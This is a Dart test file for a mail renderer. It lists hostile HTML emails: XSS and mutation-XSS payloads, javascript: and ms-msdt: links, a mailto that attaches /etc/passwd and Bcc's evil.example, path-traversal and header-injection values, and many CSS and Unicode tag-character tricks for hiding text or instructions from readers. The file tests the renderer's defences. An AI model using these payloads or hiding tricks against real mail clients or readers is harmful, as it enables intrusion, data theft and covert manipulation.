// SPDX-License-Identifier: AGPL-3.0-or-later
import 'dart:convert';

import 'package:flutter_test/flutter_test.dart';
import 'package:mail_prototype/blocks.dart';

import 'corpus.dart';
import 'probes.dart';

/// Text hidden by [css] on an element, between two visible paragraphs.
Mail hiddenBy(String name, String css) => Mail.html(
    'hidden by $name', '<!doctype html><body><p>Before</p><div style="$css">$secret</div><p>After</p>',
    shows: ['Before', 'After'], hidden: true);

/// The same through a style sheet; [body] has to contain the hidden text.
Mail hiddenBySheet(String name, String sheet, String body) => Mail.html(
    'hidden by $name', '<!doctype html><head><style>$sheet</style></head><body><p>Before</p>$body<p>After</p>',
    shows: ['Before', 'After'], hidden: true);

/// The same with a whole body, for attributes and elements that hide text.
Mail hiddenIn(String name, String html, {List<String> shows = const ['Before', 'After']}) =>
    Mail.html('hidden by $name', html, shows: shows, hidden: true);

/// Text that stays, in a mail that gets the note because something about it is not clear.
Mail noted(String name, String html) => Mail.html('note for $name', '<!doctype html><p>Before</p>$html<p>After</p>', shows: ['Before', 'After'], hidden: true);

/// [undoing] would show the text again if browsers understood it.
Mail notUndoneBy(String name, String undoing, {String hiding = '.a{display:none}', String body = '<p class=a>$secret</p>'}) =>
    hiddenBySheet('a rule that is not undone by $name', '$hiding $undoing', body);

String dataSheet(String css) => 'data:text/css,${Uri.encodeComponent(css)}';

void noLinks(RenderedMail mail) => expect(links(mail), isEmpty);
void Function(RenderedMail) warns(LinkWarning warning) => (mail) => expect(links(mail).single.warnings, contains(warning));

final hostile = [
  // Active content.
  Mail.html('script', '<p>Hello</p><script>document.write("$secret")</script>', shows: ['Hello']),
  Mail.html('script split by the parser', '<p>Hello</p><scr<script>ipt>alert(1)</script>', shows: ['Hello'],
      check: (m) => expect(m.blocks, everyElement(isA<TextBlock>()))),
  Mail.html('event handlers', '<p onclick="$secret()">Hello</p><img src=x onerror="$secret()"><body onload="$secret()">', shows: ['Hello']),
  Mail.html('svg with script', '<p>Hello</p><svg onload="$secret()"><script>$secret</script><text>$secret</text></svg>', shows: ['Hello']),
  Mail.html('mathml namespace confusion', '<p>Hello</p><math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=$secret&gt;">', shows: ['Hello']),
  Mail.html('noscript confusion', '<p>Hello</p><noscript><p title="</noscript><img src=x onerror=$secret>">', shows: ['Hello']),
  Mail.html('iframe, object and embed',
      '<p>Hello</p><iframe src="$tracker" srcdoc="$secret">$secret</iframe><object data="$tracker">$secret</object><embed src="$tracker">',
      shows: ['Hello'], check: (m) => expect(m.blocks, hasLength(1))),
  Mail.html('meta refresh and base', '<head><meta http-equiv=refresh content="0;url=$tracker"><base href="https://evil.example/"></head><p>Hello <a href="login">sign in</a></p>',
      shows: ['Hello sign in'], check: noLinks),
  Mail.html('template and dialog', '<p>Hello</p><template>$secret</template><dialog>$secret</dialog>', shows: ['Hello']),

  // Forms.
  Mail.html('form', '<form action="https://evil.example"><p>Your password:</p><input name=p value="$secret"><textarea>$secret</textarea><select><option>$secret</select><button>Send</button></form>',
      shows: ['Your password:', 'Send'], check: (m) {
    noLinks(m);
    expect(m.blocks, everyElement(isA<TextBlock>()));
  }),
  Mail.html('button with formaction', '<p>Hello</p><button formaction="https://evil.example">Go</button>', shows: ['Hello', 'Go'], check: noLinks),

  // Requests.
  Mail.html('remote images', '<p>Hello</p><img src="$tracker?u=1" alt="Logo"><img src="//tracker.example/2" srcset="$tracker 2x"><picture><source srcset="$tracker"><img src="$tracker"></picture>',
      shows: ['Hello'], check: (m) => expect(blocksOf<ImageBlock>(m).map((i) => i.bytes), everyElement(isNull))),
  Mail.html('tracking pixel', '<p>Hello</p><img src="$tracker" width=1 height=1><img src="$tracker" style="width:1px;height:1px">',
      shows: ['Hello'], check: (m) => expect(blocksOf<ImageBlock>(m), isEmpty)),
  Mail.html('requests from styles', '<head><link rel=stylesheet href="$tracker"><style>@import "$tracker";@font-face{font-family:x;src:url($tracker)}p{background:url($tracker)}</style></head><p style="background:url($tracker);cursor:url($tracker),auto">Hello</p>',
      shows: ['Hello']),
  Mail.html('requests from media', '<p>Hello</p><video poster="$tracker" src="$tracker" autoplay>$secret</video><audio src="$tracker"></audio><table background="$tracker"><tr><td>Cell</table>',
      shows: ['Hello', 'Cell']),
  Mail.html('prefetch and ping', '<head><link rel=dns-prefetch href="//tracker.example"><link rel=preload as=image href="$tracker"></head><p><a ping="$tracker" href="https://lantern.example/">Shop</a></p>',
      shows: ['Shop'], check: (m) => expect('${links(m).single.target}', 'https://lantern.example/')),
  Mail.html('local file and network share', r'<p>Hello</p><img src="file:///etc/passwd"><img src="\\evil.example\share\a.png">',
      shows: ['Hello'], check: (m) => expect(blocksOf<ImageBlock>(m), isEmpty)),

  // Links.
  for (final (name, href) in [
    ('javascript link', 'javascript:alert(1)'),
    ('javascript link with a line break', 'java&#10;script:alert(1)'),
    ('javascript link with control characters', '&#1;&#14; JaVaScRiPt:alert(1)'),
    ('data link', 'data:text/html,<script>alert(1)</script>'),
    ('file link', 'file:///Applications/Calculator.app'),
    ('link to another program', 'ms-msdt:/id'),
  ])
    Mail.html(name, '<p>Hello <a href="$href">click</a></p>', shows: ['Hello click'], check: noLinks),
  Mail.html('link text names another host', '<p><a href="https://evil.example/login">www.bank.example</a></p>',
      shows: ['www.bank.example'], check: warns(LinkWarning.textNamesOtherHost)),
  Mail.html('link with user info', '<p><a href="https://bank.example@evil.example/">Sign in</a></p>',
      shows: ['Sign in'], check: warns(LinkWarning.containsUserInfo)),
  Mail.html('link with imitated letters', '<p><a href="https://bаnk.example/">Sign in</a></p>',
      shows: ['Sign in'], check: warns(LinkWarning.internationalHost)),
  Mail.html('link with punycode', '<p><a href="https://xn--bnk-5cd.example/">Sign in</a></p>',
      shows: ['Sign in'], check: warns(LinkWarning.internationalHost)),
  Mail.html('mailto with attachment', '<p><a href="mailto:a@b.example?subject=Hi&attach=/etc/passwd&bcc=spy@evil.example">Write</a></p>',
      shows: ['Write'], check: (m) => expect('${links(m).single.target}', 'mailto:a@b.example?subject=Hi')),

  // Hidden text, inline.
  hiddenBy('display', 'display:none'),
  hiddenBy('display with a comment and capitals', 'DiSpLaY/**/:/* x */NONE ! important'),
  hiddenBy('display with a CSS escape', r'displa\79 : n\6fne'),
  hiddenBy('visibility', 'visibility:hidden'),
  hiddenBy('font size', 'font-size:0'),
  hiddenBy('one pixel font', 'font:1px/1px Arial'),
  hiddenBy('opacity', 'opacity:0.01'),
  hiddenBy('white on white', 'color:#fff'),
  hiddenBy('nearly white on white', 'color:rgb(253, 254, 255)'),
  hiddenBy('transparent colour', 'color:rgba(0,0,0,0)'),
  hiddenBy('colour in HSL', 'color:hsl(0, 0%, 100%)'),
  hiddenBy('fill colour', '-webkit-text-fill-color:white'),
  hiddenBy('same dark colours', 'background:#111;color:#121212'),
  hiddenBy('zero height', 'max-height:0;overflow:hidden'),
  hiddenBy('zero line height', 'line-height:0;overflow:hidden'),
  hiddenBy('position', 'position:absolute;left:-9999px'),
  hiddenBy('text indent', 'text-indent:-200em'),
  hiddenBy('clip', 'position:absolute;clip:rect(0,0,0,0)'),
  hiddenBy('transform', 'transform:scale(0)'),
  hiddenBy('a variable', '--x:none;display:var(--x)'),
  Mail.html('hidden by attributes', '<p>Before</p><p hidden>$secret</p><font color="#ffffff">$secret</font><table bgcolor=black><tr><td><font color=black>$secret</font></table><p>After</p>',
      shows: ['Before', 'After'], hidden: true),
  Mail.html('hidden table cells and list items', '<table><tr><th>Item</th></tr><tr style="display:none"><td>$secret</td></tr><tr><td style="font-size:0">$secret</td></tr><tr><td>Lamp</td></tr></table><ul><li style="display:none">$secret<li>One</ul>',
      shows: ['Item', 'Lamp', 'One'], hidden: true),

  // Boxes that cut their content off.
  hiddenBy('zero height that scrolls by itself', 'height:0;overflow:auto'),
  hiddenBy('zero height that scrolls', 'height:0;overflow:scroll'),
  hiddenBy('zero height, one axis', 'height:0;overflow-y:auto'),
  hiddenBy('zero width', 'width:0;overflow:auto;white-space:nowrap'),
  hiddenBy('zero logical height', 'block-size:0;overflow:hidden'),
  hiddenBy('containment', 'height:0;contain:paint'),
  hiddenBy('two pixel height', 'height:2px;overflow:hidden'),
  hiddenBy('four pixel maximum height that scrolls', 'max-height:4px;overflow:auto'),
  hiddenBy('a low box around large text', 'font-size:5px;height:6px;overflow:hidden"><span style="font-size:40px;line-height:2">$secret</span></div><div style="display:none'),
  hiddenBy('a low line', 'line-height:0.1;overflow:hidden'),
  hiddenBy('a computed height', 'height:calc(1px - 1px);overflow:hidden'),

  // Size and position.
  hiddenBy('zoom', 'zoom:0.01'),
  hiddenBy('zoom in percent', 'zoom:5%'),
  hiddenBy('zoom in two steps', 'zoom:0.3"><div style="zoom:0.3">$secret</div></div><div style="display:none'),
  hiddenBy('a small scale', 'transform:scale(0.12)'),
  hiddenBy('the scale property', 'scale:0.05'),
  hiddenBy('a top offset of 250 pixels', 'position:absolute;top:-250px'),
  hiddenBy('a top offset of 40 pixels', 'position:absolute;top:-40px'),
  hiddenBy('a left offset of 120 pixels', 'position:absolute;left:-120px'),
  hiddenBy('a relative offset', 'position:relative;left:-150px'),
  hiddenBy('a negative margin', 'margin-left:-200px'),
  hiddenBy('a negative margin in the short form', 'margin:0 0 0 -200px'),
  hiddenBy('an inset', 'position:fixed;inset:-90px auto auto 0'),
  hiddenBy('two offsets that add up', 'position:relative;left:-80px"><div style="position:relative;left:-80px">$secret</div></div><div style="display:none'),
  hiddenBy('a small text indent', 'text-indent:-150px'),
  hiddenBy('a translation', 'transform:translateX(-90px) translateX(-90px)'),
  hiddenBy('a computed offset', 'position:absolute;left:calc(-1 * 500px)'),
  hiddenBy('faded parents', 'opacity:.3"><div style="opacity:.3"><div style="opacity:.3">$secret</div></div></div><div style="display:none'),

  // Which declaration wins.
  hiddenBy('a declaration before an invalid one', 'display:none;display:nonsense'),
  hiddenBy('a colour before an invalid one', 'color:#fff;color:nonsense'),
  hiddenBy('a size before an invalid one', 'font-size:0;font-size:nonsense'),
  hiddenBy('the short form of the font', 'font-size:16px;font:0/0 Arial'),
  hiddenBy('the short form of the background', 'background-color:#000;background:#fff;color:#fff'),
  hiddenBy('a background without its picture', 'background-image:url(missing.png);background:#fff;color:#fff'),
  hiddenBy('a fill colour of the parent', '-webkit-text-fill-color:#fff"><span style="color:#000">$secret</span></div><div style="display:none'),
  hiddenBy('a link with the colour of its parent', 'color:#fff"><a href="https://lantern.example/" style="color:inherit;text-decoration:none">$secret</a></div><div style="display:none'),
  hiddenBy('a colour before a broken function', 'color:#fff;color:rgb(a,b,c)'),
  hiddenBy('a display value before an impossible pair', 'display:none;display:grid grid'),

  // Rare ways, found by trying them in Chrome.
  hiddenBy('a system colour', 'color:Canvas'),
  hiddenBy('an outline in the colour of the page', '-webkit-text-stroke:3px white'),
  hiddenBy('opacity with an exponent', 'opacity:1e-3'),
  hiddenBy('an offset with an exponent', 'position:absolute;left:-9e3px'),
  hiddenBy('an offset from the right', 'position:absolute;right:700px'),
  hiddenBy('a fixed place below the window', 'position:fixed;top:400vh'),
  hiddenBy('a quarter turn', 'transform:rotateY(0.25turn)'),
  hiddenBy('the rotate property', 'rotate:x 90deg'),
  hiddenBy('skewing', 'transform:skewX(90deg)'),
  hiddenBy('perspective', 'transform:perspective(1px) translateZ(2px)'),
  hiddenBySheet('a rule after an unknown one', '@starting-style{.a{color:red}} .a{display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('an attribute in other case', '[class=A i]{display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('an attribute value with capitals', '[title="Big"]{display:none}', '<p title=Big>$secret</p>'),
  hiddenBySheet('a rule for all but print', '@media not print{.a{display:none}}', '<p class=a>$secret</p>'),
  hiddenBySheet('a rule for all but wide windows', '@media not all and (min-width:9999px){.a{display:none}}', '<p class=a>$secret</p>'),
  hiddenBySheet('a rule with a range', '@media (100px <= width){.a{display:none}}', '<p class=a>$secret</p>'),
  hiddenBySheet('the first line', '.a::first-line{color:#fff}', '<p class=a>$secret</p>'),
  hiddenIn('details with a shared name', '<p>Before</p><details name=a open><summary>One</summary>1</details><details name=a open><summary>Two</summary>$secret</details><p>After</p>'),
  Mail.html('brackets of ruby text', '<p>Before</p><ruby>a<rp>$secret</rp></ruby><p>After</p>', shows: ['Before', 'After']),

  // Attributes and elements.
  hiddenIn('the text colour of the body', '<body text="#ffffff"><p><font color=black>Before</font></p><p>$secret</p><p><font color=black>After</font></p>'),
  hiddenIn('the link colour of the body', '<body link=white><p>Before</p><p><a href="https://lantern.example/" style="text-decoration:none">$secret</a></p><p>After</p>'),
  hiddenIn('a colour attribute with seven digits', '<p>Before</p><p><font color="fffffff">$secret</font></p><p>After</p>'),
  hiddenIn('the body colour inside an old table', '<body text=white><div style="color:#000">Before<table><tr><td>$secret</td></tr></table>After</div>'),
  hiddenIn('closed details', '<p>Before</p><details><summary>More</summary>$secret<p>$secret</p><summary>$secret</summary></details><p>After</p>', shows: ['Before', 'More', 'After']),
  hiddenIn('a popover', '<p>Before</p><div popover>$secret</div><p>After</p>'),
  Mail.html('content of a meter', '<p>Before</p><meter value=1>$secret</meter><p>After</p>', shows: ['Before', 'After']),
  hiddenIn('white alternative text', '<p>Before</p><div style="color:#fff"><img src="missing.png" alt="$secret" width=200 height=50></div><p>After</p>'),
  hiddenIn('alternative text without size', '<p>Before</p><div style="font-size:0"><img src="missing.png" alt="$secret" width=200 height=50></div><p>After</p>'),
  hiddenIn('invisible alternative text', '<p>Before</p><div style="visibility:hidden"><img src="missing.png" alt="$secret" width=200 height=50></div><p>After</p>'),

  // Hidden text, through style sheets.
  hiddenBySheet('a class', '.a{display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('a class in other case', '.A{display:none}', '<p class=a>$secret</p>'),
  hiddenIn('a class in other case without a doctype', '<style>.A{display:none}</style><p>Before</p><p class=a>$secret</p><p>After</p>'),
  hiddenBySheet('a media rule', '@media screen and (min-width:1px){.a{display:none}}', '<p class=a>$secret</p>'),
  hiddenBySheet('a layer', '@layer x{.a{display:none}}', '<p class=a>$secret</p>'),
  hiddenBySheet('a nested rule', '.o{color:red; .a{display:none}}', '<div class=o><p class=a>$secret</p></div>'),
  hiddenBySheet('counting', 'p:nth-of-type(2n){display:none}', '<p>$secret</p>'),
  hiddenBySheet('negation', '.a:not(:hover){display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('a selector we do not know', '.a:is(p){display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('importance', '.a{display:none!important}', '<p class=a style="display:block">$secret</p>'),

  // Undone only in appearance: browsers ignore the second declaration.
  hiddenBy('a colour before a word too many', 'color:#fff;x color:#000'),
  hiddenBy('a colour before a block', 'color:#fff;{color:#000;}'),
  hiddenBy('a colour before square brackets', 'color:#fff;[color:#000;]'),
  hiddenBy('a colour before round brackets', 'color:#fff;(color:#000;)'),
  hiddenBy('a display value before a word too many', 'display:none;x display:block'),
  hiddenBy('a display value before a wrong mark of importance', 'display:none;display:block !important important'),
  hiddenBy('a display value before an unknown mark', 'display:none;display:block !x'),
  hiddenBy('a display value of another browser', 'display:none;display:-moz-box'),
  hiddenBy('a size before one without a family', 'font-size:0;font:16px'),
  hiddenBy('a size before a broken list of families', 'font-size:0;font:16px Arial,'),
  hiddenBy('a size without a unit', 'font-size:0;font-size:16'),
  hiddenBy('a width that is none', 'width:0;width:none;overflow:hidden;white-space:nowrap'),
  hiddenBy('a colour before mixed separators', 'color:#fff;color:rgb(0 0,0)'),
  hiddenBy('a background before one with too many places', 'background:#fff;color:#fff;background:#000 0 0 0 0 0'),
  hiddenBy('a colour before a broken string', 'color:#fff;font-family:"x\ny;color:#000"'),
  hiddenBy('a clip path before an unknown one', 'clip-path:circle(0);clip-path:none none'),
  hiddenBy('a filter before a broken one', 'filter:opacity(0);filter:grayscale(x)'),
  hiddenBy('a custom property that looks like a colour', 'color:#fff;--x:{;color:#000}'),

  // The same with rules that do not apply.
  notUndoneBy('an unknown media feature', '@media (foo:bar){.a{display:block}}'),
  notUndoneBy('a media rule for tiny windows', '@media (max-height:1px){.a{display:block}}'),
  notUndoneBy('a media rule for unknown devices', '@media tv{.a{display:block}}'),
  notUndoneBy('a broken media rule', '@media screen and max-width:9999px{.a{display:block}}'),
  notUndoneBy('a media rule with an unknown function', '@media foo(1){.a{display:block}}'),
  notUndoneBy('a question for an unknown feature', '@supports (display:foo){.a{display:block}}'),
  notUndoneBy('a question with "not"', '@supports not (display:block){.a{display:block}}'),
  notUndoneBy('a container that is too small', '@container (min-width:9999px){.a{display:block}}'),
  notUndoneBy('a scope that does not exist', '@scope (.zz){.a{display:block}}'),
  notUndoneBy('a layer', '@layer x{.a{display:block}}'),
  notUndoneBy('an earlier layer', '@layer x,y;@layer y{.a{display:none}}@layer x{.a{display:block}}', hiding: ''),
  notUndoneBy('a layer without importance', '@layer x{.a{display:none!important}} .a{display:block!important}', hiding: ''),
  notUndoneBy('an unknown rule', '@foo x{.a{display:block}}'),
  notUndoneBy('a sheet for print', '</style><style media=print>.a{display:block}'),
  notUndoneBy('a sheet of another kind', '</style><style type=text/x>.a{display:block}'),
  notUndoneBy('a sheet inside a template', '</style><template><style>.a{display:block}</style></template><style>'),
  notUndoneBy('a second named sheet', '</style><style title=x>.b{top:0}</style><style title=y>.a{display:block}'),
  notUndoneBy('a selector with an unknown part', '.a,.b:foo{display:block}'),
  notUndoneBy('an unknown pseudo-element', '.a,.b::foo{display:block}'),
  notUndoneBy('a list with an empty place', '.a,{display:block}'),
  notUndoneBy('a wrong negation', '.a:not(::before){display:block}'),
  notUndoneBy('":is" for another element', '.a:is(div){color:#000}', hiding: '.a{color:#fff}'),
  notUndoneBy('":has" without a match', '.a:has(b){color:#000}', hiding: '.a{color:#fff}'),
  notUndoneBy('":has" and a size', '.a:has(b){font-size:16px}', hiding: '.a{font-size:0}'),
  notUndoneBy('":where" without weight', ':where(#b.a){display:block}', body: r'<p class=a id=b>$secret</p>'),
  notUndoneBy('a class in other case', '.A{display:block}'),
  notUndoneBy('an import that comes too late', '@import url("${dataSheet('.a{display:block}')}");'),
  hiddenBySheet('a rule after a list with an error', '.b:is(p,,x) > {color:red} .a{display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('a rule after a stray bracket', '.b{color:red}} .a{display:none} .a{display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('a rule after the start of a comment in HTML', '<!-- .a{display:none} -->', '<p class=a>$secret</p>'),
  hiddenIn('a policy against styles', '<meta http-equiv=Content-Security-Policy content="style-src \'none\'"><p>Before</p><p><font color=white style="color:#000">$secret</font></p><p>After</p>'),

  // Selectors that every browser knows.
  hiddenBySheet('":is" with a list', '.a:is(p,div){display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('":not" with a list', '.a:not(.b,.c){display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('":where" with a list', ':where(.b,.a){display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('the root', 'html:root .a{display:none}', '<p class=a>$secret</p>'),
  hiddenBySheet('":has"', 'div:has(> .b){display:none}', '<div>$secret<i class=b></i></div>'),
  hiddenBySheet('an empty element before it', 'i:empty + p{display:none}', '<i></i><p>$secret</p>'),
  hiddenBySheet('a child of an outer ancestor', '.o > p b{display:none}', '<div class=o><p><i><b>$secret</b></i></p></div>'),
  hiddenBySheet('a nested rule with "&"', '.o{&.p .a{display:none}}', '<div class="o p"><p class=a>$secret</p></div>'),
  hiddenBySheet('a question that is answered', '@supports (display:grid) and (not (display:foo)){.a{display:none}}', '<p class=a>$secret</p>'),
  hiddenBySheet('an animation', '@keyframes k{from,to{opacity:0}} .a{animation:k 1s infinite}', '<p class=a>$secret</p>'),

  // Style sheets inside addresses.
  hiddenIn('a data link', '<!doctype html><head><link rel=stylesheet href="${dataSheet('.a{display:none}')}"></head><p>Before</p><p class=a>$secret</p><p>After</p>'),
  hiddenIn('a data link in base64', '<!doctype html><head><link rel="StyleSheet" href="data:text/css;charset=utf-8;base64,${base64.encode(utf8.encode('.a{display:none}'))}"></head><p>Before</p><p class=a>$secret</p><p>After</p>'),
  hiddenBySheet('a data import', '@import url(${dataSheet('.a{display:none}')});', '<p class=a>$secret</p>'),
  hiddenBySheet('a data import as text', '@import "${dataSheet('.a{display:none}')}" screen;', '<p class=a>$secret</p>'),
  hiddenBySheet('an import inside an import', '@import "${dataSheet('@import "${dataSheet('.a{display:none}')}";')}";', '<p class=a>$secret</p>'),
  notUndoneBy('a data link for print', '</style><link rel=stylesheet media=print href="${dataSheet('.a{display:block}')}"><style>'),
  notUndoneBy('an alternate data link', '</style><link rel="alternate stylesheet" title=x href="${dataSheet('.a{display:block}')}"><style>'),
  notUndoneBy('a data import into a layer', '', hiding: '@import "${dataSheet('.a{display:block}')}" layer(x); .a{display:none}'),
  notUndoneBy('a data link cut off at a "#"', '</style><link rel=stylesheet href="data:text/css,.b{color:#fff} .a{display:block}"><style>'),

  // Layout.
  hiddenBy('an indent by the whole width', 'text-indent:100%;white-space:nowrap;overflow:hidden'),
  hiddenBy('a child at the right of a box that cuts', 'position:relative;overflow:hidden;height:20px"><div style="position:absolute;left:100%">$secret</div></div><div style="display:none'),
  hiddenBy('a child below a box that cuts', 'position:relative;overflow:hidden;height:20px"><div style="position:absolute;top:100px">$secret</div></div><div style="display:none'),
  hiddenBy('a child below a box without height', 'position:relative;overflow:hidden"><div style="position:relative;top:100px">$secret</div></div><div style="display:none'),
  hiddenBy('a child moved right in a narrow box', 'overflow:hidden;width:200px"><div style="transform:translateX(200px)">$secret</div></div><div style="display:none'),
  hiddenBy('padding in a low box', 'overflow:hidden;height:20px"><div style="padding-top:30px">$secret</div></div><div style="display:none'),
  hiddenBy('its own padding in a low box', 'overflow:hidden;height:20px;padding-top:20px;box-sizing:border-box'),
  hiddenBy('content before it in a low box', 'overflow:hidden;height:20px"><br><br>$secret</div><div style="display:none'),
  hiddenBy('blocks before it in a low box', 'overflow:hidden;height:20px"><div style="height:40px"></div>$secret</div><div style="display:none'),
  hiddenBy('a high line in a low box', 'overflow:hidden;height:20px;line-height:200px'),
  hiddenBy('a long line in a narrow box', 'overflow:hidden;width:60px;white-space:nowrap">${'&nbsp;' * 60}$secret</div><div style="display:none'),
  hiddenBy('an empty row of a grid', 'display:grid;grid-template-rows:0"><div style="overflow:hidden">$secret</div></div><div style="display:none'),
  hiddenBy('a row with a share of nothing', 'display:grid;grid-template-rows:0fr"><div style="overflow:hidden">$secret</div></div><div style="display:none'),
  hiddenBy('an empty column of a grid', 'display:grid;grid-template-columns:0 1fr"><div style="overflow:hidden">$secret</div></div><div style="display:none'),
  hiddenBy('an empty flexible box', 'display:flex"><div style="flex-basis:0;overflow:hidden">$secret</div></div><div style="display:none'),
  hiddenBy('an empty flexible box in the short form', 'display:flex"><div style="flex:0 0 0px;overflow:hidden">$secret</div></div><div style="display:none'),
  hiddenBy('full height of nothing', 'height:0"><div style="height:100%;overflow:hidden">$secret</div></div><div style="display:none'),
  hiddenBy('a limit of lines', 'display:-webkit-box;-webkit-box-orient:vertical;-webkit-line-clamp:1;overflow:hidden"><p>Text</p><p>$secret</p></div><div style="display:none'),
  hiddenBy('a size that ignores the content', 'contain:size;overflow:hidden'),
  hiddenBy('an offset from the right by far', 'position:relative;right:300px'),
  hiddenBy('a place below the background', 'background:#fff"><div style="position:relative;z-index:-1">$secret</div></div><div style="display:none'),
  hiddenBy('the inside of a column', 'display:table-column'),

  // Painting.
  hiddenBy('inverted colours', 'filter:invert(1)'),
  hiddenBy('inverted colours behind it', 'backdrop-filter:invert(1)'),
  hiddenBy('a blend mode', 'background:#fff;isolation:isolate"><div style="mix-blend-mode:screen">$secret</div></div><div style="display:none'),
  hiddenBy('adjusted letters', 'font-size-adjust:0'),
  hiddenBy('a path far away', 'position:absolute;offset-path:path(\'M -900 0 L -901 0\')'),
  hiddenBy('a font made small', 'font-family:tiny,sans-serif"><style>@font-face{font-family:tiny;src:local("Arial"),local("Liberation Sans"),local("DejaVu Sans");size-adjust:0%}</style>$secret</div><div style="display:none'),
  hiddenBy('a matrix without size', 'transform:matrix(0,0,0,0,0,0)'),
  hiddenBy('a matrix that moves', 'transform:matrix(1,0,0,1,-900,0)'),
  hiddenBy('a mark over the text', 'text-decoration:line-through #fff 80px'),
  hiddenBy('white in OKLCH', 'color:oklch(1 0 0)'),
  hiddenBy('nearly white in OKLCH', 'color:oklch(99% 0.01 90)'),
  hiddenBy('white in OKLab', 'color:oklab(100% 0 0)'),
  hiddenBy('white in HWB', 'color:hwb(0 100% 0%)'),
  hiddenBy('a gradient of its own colour', 'background:linear-gradient(#000,#111);color:#000'),
  hiddenBy('everything taken back except the hiding', 'all:unset;display:none'),

  // Shown, but with the note.
  noted('a function for colours that is not understood', '<p style="color:lab(20% 0 0)">Text</p>'),
  noted('an unknown property', '<p style="text-visibility:none">Text</p>'),
  noted('a box that may cover text', '<p>Text</p><div style="position:absolute;top:0;background:#fff;width:600px;height:200px"></div>'),
  noted('a pseudo-element that may cover text', '<style>.a::after{content:"";position:absolute;inset:0;background:#fff}</style><p class=a>Text</p>'),
  noted('a gradient that comes close to the text', '<p style="background:linear-gradient(#fff,#000)">Text</p>'),
  noted('a style sheet that is not loaded', '<link rel=stylesheet href="$tracker"><p>Text</p>'),
  noted('an import that is not loaded', '<style>@import "$tracker";</style><p>Text</p>'),
  noted('text drawn backwards', '<p><bdo style="unicode-bidi:bidi-override;direction:rtl">Text</bdo></p>'),

  // Misleading characters.
  Mail.html('reversed text', '<p>Invoice\u202Efdp.exe\u202C and in\u200Bvis\u2060ible</p>', shows: ['Invoicefdp.exe and invisible']),
  Mail.html('hidden instructions in tag characters', '<p>Hello${String.fromCharCodes([for (final c in secret.codeUnits) 0xE0000 + c])}!</p>', shows: ['Hello!']),

  // Structure.
  Mail('html in a plain part', bytes('${headers('x')}Content-Type: text/plain\n\nHello <script>alert(1)</script>\n'),
      shows: ['Hello <script>alert(1)</script>'], check: noLinks),
  Mail('markup split over two parts',
      multipart('mixed', [part('text/html', '<p>First</p><img src="$tracker?'), part('text/html', '"><p>Second</p>')]),
      shows: ['First', 'Second'], check: (m) => expect(blocksOf<ImageBlock>(m), isEmpty)),
  Mail('svg as inline image', multipart('related', [
    part('text/html', '<p>Hello</p><img src="cid:a">'),
    imagePart('a', type: 'image/svg+xml', data: utf8.encode('<svg onload="$secret()"/>')),
  ]), shows: ['Hello'], check: (m) => expect(blocksOf<ImageBlock>(m), isEmpty)),
  Mail.html('data image that is a page', '<p>Hello</p><img src="data:image/png;base64,${base64.encode(utf8.encode('<script>$secret</script>'))}">',
      shows: ['Hello'], check: (m) => expect(blocksOf<ImageBlock>(m), isEmpty)),
  Mail('attachment name with a path', multipart('mixed', [
    part('text/plain', 'See file'),
    part('application/octet-stream', 'x', extra: 'Content-Disposition: attachment; filename="=?utf-8?Q?../../.ssh/=E2=80=AEconfig?="\n'),
  ]), shows: ['See file'], check: (m) => expect(m.attachments.single.name, '.._.._.ssh_config')),
  Mail('header injection in the subject', mime('<p>Hello</p>', subject: '=?utf-8?Q?Hi=0D=0ABcc:_spy=E2=80=AE?='),
      shows: ['Hello'], check: (m) => expect(m.subject, 'Hi Bcc: spy')),
  Mail.html('one hundred thousand nested elements', '${'<div>' * 100000}Deep', fallback: true),
  Mail('two thousand nested parts', bytes('${headers('x')}${[for (var i = 0; i < 2000; i++) 'Content-Type: multipart/mixed; boundary="b$i"\n\n--b$i\n'].join()}\nHello'), fallback: true),
  Mail.html('huge style sheet', '<style>${[for (var i = 0; i < 40000; i++) 'div div div .c$i{color:red}'].join()}</style>${'<div>Hi</div>' * 5000}', fallback: true),
  ...hiddenProbes,
];
